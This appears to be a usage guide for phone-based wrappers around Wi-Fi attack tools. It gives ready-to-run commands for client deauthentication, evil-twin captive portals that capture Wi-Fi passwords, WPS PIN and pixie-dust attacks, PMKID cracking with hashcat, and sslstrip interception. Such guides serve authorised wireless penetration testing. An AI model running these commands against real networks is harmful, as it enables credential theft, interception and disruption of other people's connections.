# Usage guide — every tool, one page per attack

All wrappers pick the radio by **driver**, switch monitor mode **in place**,
lock the channel if you ask for one, and put the radio back to managed when
the tool exits. You normally do not have to touch `usbwlan` at all.

> Authorized testing only.

## 1. Before anything

```sh
usbwlan status          # both radios, driver, mode
usbwlan speed           # 12 Mb/s = brownout, monitor TX will die
wifi-tool status        # roles as the wrappers see them
```

Expected:

```
IFACE      DRIVER       ROLE
usbwlan0   rtl88x2bu    AP (2.4+5 GHz)
usbwlan1   mt7601u      monitor / deauth / client
```

Hardware rules:

* battery above 50 %, powered hub, DWA on a stable port (2-1.3 here);
* never put a monitor VIF on the radio that is injecting;
* the DWA cannot associate to an AP — use the MT as client.

## 2. Environment variables

| Variable | Effect |
|---|---|
| `WIFI_CHANNEL=6` | lock the monitor interface to a channel |
| `WIFI_IFACE=usbwlan1` | force an interface instead of the role default |
| `WIFI_NO_RESTORE=1` | leave the radio in monitor mode when the tool exits |
| `KISMET_HOP=false` | stop kismet from channel-hopping |
| `WIFI_DRY_RUN=1` | print the exact command instead of running it (works with no hardware) |

Every wrapper also accepts `--wifi-channel=N`.

Check what a wrapper would do before touching the radios:

```sh
WIFI_DRY_RUN=1 wifiphisher-phone -p firmware-upgrade
# [i] AP on usbwlan0 (...), deauth/capture on usbwlan1 (...)
# [dry-run] wifiphisher -aI usbwlan0 -eI usbwlan1 -p firmware-upgrade
```

---

## 3. wifite — the all-rounder

```sh
wifite-phone                          # interactive: scans, lists targets
wifite-phone -i usbwlan1              # force the MT
wifite-phone --wps                    # WPS-only
wifite-phone --pmkid                  # PMKID-only
wifite-phone --wpa --dict /tmp/rockyou.txt
wifite-phone --wps --wps-pixie        # pixie dust only
```

What happens: `wifite` runs `airmon-ng start usbwlan1` (our shim), which
switches the MT to monitor **without renaming it**, so wifite sees
`usbwlan1` and never falls back to `iw`.

Notes:

* `wifite --kill` is neutralised — it will warn about `wpa_supplicant` and
  `NetworkManager` and continue.
* Handshakes land in `hs/` next to the working directory.
* Wifite needs a client on the target for a handshake; PMKID does not.

---

## 4. wifiphisher — phishing / captive portal

```sh
wifiphisher-phone                                  # pick a target from the TUI
wifiphisher-phone -e "FreeWiFi"                    # fixed SSID, no scan
wifiphisher-phone -p firmware-upgrade              # a specific scenario
wifiphisher-phone -p firmware-upgrade -iI rmnet_data1   # + internet sharing
```

Roles are automatic:

```
[phone-patch] AP interface: usbwlan0 (rtl88x2bu)
[phone-patch] deauth/capture interface: usbwlan1 (mt7601u)
```

* AP = DWA (2.4 + 5 GHz), deauth = MT. No monitor VIF on the DWA phy, which
  is what keeps its beacons and assoc responses alive.
* The firewall patch creates only `WIFIPHISHER_PRE` / `WIFIPHISHER_POST` in
  the nat table. Android's rules are untouched; a clean exit removes both
  chains.
* Credentials are printed in the console and, with `--logging`, written to
  the credential log path.
* If the target is 5 GHz, add `-dC 36 40 44 48` and run the AP on the DWA
  (default).

Stop with `Ctrl-C`; the nat chains are removed by `on_exit()`.

---

## 5. fluxion — captive portal, handshake-verified

```sh
fluxion-phone
```

`fluxion-phone` passes `--ap-interface usbwlan0 --jammer-interface usbwlan1`.

Flow:

1. **Scan** → pick the target.
2. **Verify handshake** — fluxion wants a handshake for the target. Capture it
   first with `airgeddon-phone` or `wifite-phone --wpa`; fluxion can also
   capture one itself in the "Handshake Snooper" attack.
3. **Captive Portal** attack → pick the same target.
4. Fluxion renames the radios to `fluxwl0`/`fluxwl1`, puts the jammer in
   monitor, creates the AP VIF on the DWA, starts hostapd + lighttpd +
   dnsmasq.
5. The victim types the password; fluxion checks it against the handshake and
   shows it in the console.

Notes:

* `--auto` implies killer mode; the kill loop is patched out, so it is safe.
* `-r/--reloader` is patched out; use `usbwlan reload-wifi2` if a driver
  really needs reloading.
* If the DWA AP VIF misbehaves, swap roles:
  `fluxion-phone --ap-interface usbwlan1 --jammer-interface usbwlan0`
  (2.4 GHz only).
* After a crash the interfaces may still be named `fluxwlN`:
  `usbwlan heal-wifi1; usbwlan heal-wifi2`.

---

## 6. fern-wifi-cracker — GUI

```sh
DISPLAY=:1 fern-wifi-cracker
```

1. Pick the card in the dropdown (`usbwlan1` for 2.4 GHz work).
2. **Enable Monitor Mode** — fern runs `airmon-ng start`, the shim switches
   the card in place, and fern now accepts the card name instead of insisting
   on `mon0`.
3. **Scan for Access points**, then use the WPS / WPA / WEP tabs.

Fern's "kill conflicting processes" step is disabled; it will not touch
`wpa_supplicant` or `NetworkManager`.

---

## 7. kismet — passive capture

```sh
kismet-phone                       # hops channels on the MT
KISMET_HOP=false kismet-phone      # stay on one channel
```

The wrapper starts kismet with
`-c usbwlan1:type=linuxwifi,channel_hop=...` after putting the MT in monitor
mode. Web UI: <http://127.0.0.1:2501>. Logs: `~/.kismet/` by default.

Kismet is receive-only here; it never transmits.

---

## 8. WPS: wash → reaver / bully

```sh
# 1. find WPS-enabled APs (MT on channel 6, 60 s)
wash-phone -c 6 -s

# 2a. pixie dust (fast, works on many routers)
reaver-phone -b AA:BB:CC:DD:EE:FF -c 6 -K 1 -vv

# 2b. classic PIN attack
reaver-phone -b AA:BB:CC:DD:EE:FF -c 6 -vv -L -N

# 2c. alternative implementation
bully-phone -b AA:BB:CC:DD:EE:FF -c 6 -d -v 3
```

`wash-phone` prints BSSID, channel, WPS version, lock state and RSSI. A locked
`WPS Locked: Yes` means the AP will reject PIN attempts — wait or move on.

Pixie dust needs `pixiewps` (installed). Reaver saves progress in
`~/.reaver/`; use `-s` to resume.

---

## 9. PMKID / handshake with hcxdumptool

```sh
# capture (MT is fine; the DWA also works for PMKID)
hcxdumptool-phone -o /root/pmkid.pcapng --enable_status=1

# convert + crack
hcxpcapngtool -o /root/pmkid.22000 /root/pmkid.pcapng
gunzip -c /usr/share/wordlists/rockyou.txt.gz > /tmp/rockyou.txt
hashcat -m 22000 -D 1 /root/pmkid.22000 /tmp/rockyou.txt
hashcat -m 22000 --show /root/pmkid.22000
```

`-D 1` forces CPU (no GPU in the chroot). Add
`-r /usr/share/hashcat/rules/best64.rule` for a second pass.

---

## 10. bettercap — MITM / sniffing

```sh
bettercap-phone -eval "net.probe on; net.sniff on"
bettercap-phone -eval "set http.proxy.sslstrip true; http.proxy on"
```

The wrapper sets the MT to monitor and runs
`bettercap -iface usbwlan1`. For a rogue AP + proxy, use `wifiphisher-phone`
or `airgeddon-phone` instead — bettercap alone cannot create the AP.

---

## 11. Low-level tools

```sh
# scan
airodump-phone --band abg -c 6 -w /root/scan

# deauth (broadcast, DWA or MT)
aireplay-phone -0 0 -a AA:BB:CC:DD:EE:FF

# beacon flood / deauth amok
mdk4-phone b -c 6 -s 200
mdk4-phone d -c 6

# fake AP (broadcast TX; no unicast responses on the DWA)
airbase-phone -e "TestAP" -c 6

# legacy mdk3 (same shape as mdk4: interface first)
mdk3-phone d -c 6

# export the radio over TCP for a remote aircrack-ng
airserv-phone -p 666

# WPA/TKIP injection toolkit
airventriloquist-phone -d
```

`mdk4-phone` puts the interface **first**: `mdk4 <iface> <mode>`. The wrapper
does that for you.

Remember: `aireplay-ng --test` and `mdk4 d` counters are not injection proofs.
Use `usbwlan verify-tx wifi1 6 10`.

### GUI / legacy tools

* `sparrow-wifi` is a GUI scanner. It talks to `iw`/`airmon-ng` directly, so
  it inherits the shim, but it is not wrapped — start it on the live display:
  `DISPLAY=:1 sparrow-wifi`.
* `wifi-honey` cannot work on this hardware: it hardcodes **five** monitor
  interfaces (`mon0`..`mon4`) to run five `airbase-ng` instances at once. No
  USB radio here exposes five VIFs. Use `wifiphisher-phone` or
  `fluxion-phone` for multi-SSID honey pots instead.
* `hostapd-mana` / `hostapd-wpe` are config-driven (`interface=` inside the
  config), not interface-flag driven. They are used by airgeddon's enterprise
  Evil Twin, which is already patched.

---

## 12. After the tool exits

The wrappers restore managed mode. If something is left behind:

```sh
usbwlan status
usbwlan managed --wifi1
usbwlan managed --wifi2
```

If an interface lost its canonical name (`fluxwl0`, `wlan0`, `wlx...`):

```sh
usbwlan heal-wifi1
usbwlan heal-wifi2
```

If `nmcli` shows `unavailable` for both radios, the NM supplicant died:

```sh
usbwlan managed --wifi1
```

---

## 13. Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `no USB radio found` | hub unplugged / driver not loaded | `lsusb`, `usbwlan load-wifi1`, `usbwlan load-wifi2` |
| tool sees `wlan0` instead of `usbwlan1` | rename race | `usbwlan heal-wifi1` |
| monitor mode "succeeds" but no packets | interface is on a dead channel | `WIFI_CHANNEL=6 wifite-phone` |
| deauth does nothing | AP is 5 GHz and jammer is 2.4 GHz | match the band, or use the DWA as jammer |
| DWA cannot join an AP | driver drops unicast auth | use the MT as client |
| `iptables: No chain/target/match` | something still calls the stock wifiphisher firewall | re-run `sudo ./apply.sh` |
| both radios `unavailable` after a tool | a tool killed `wpa_supplicant` | `usbwlan managed --wifi1` |
| fluxion aborts at "interface allocation" | leftover `fluxwlN` names | `usbwlan heal-wifi1`, `usbwlan heal-wifi2` |
| fern says "Monitor Mode not enabled" | running an unpatched fern | `sudo ./apply.sh` then `./verify.sh` |
